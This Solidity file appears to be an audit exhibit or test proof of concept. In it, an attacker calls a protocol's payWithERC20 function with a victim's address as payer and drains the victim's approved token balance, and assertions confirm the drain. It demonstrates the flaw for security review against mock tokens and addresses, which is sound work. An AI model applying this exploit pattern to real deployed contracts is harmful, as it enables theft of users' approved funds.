// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L02_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim has tokens and approves the protocol (normal setup for fee payment)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Attacker drains the victim's full approved balance in one call
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
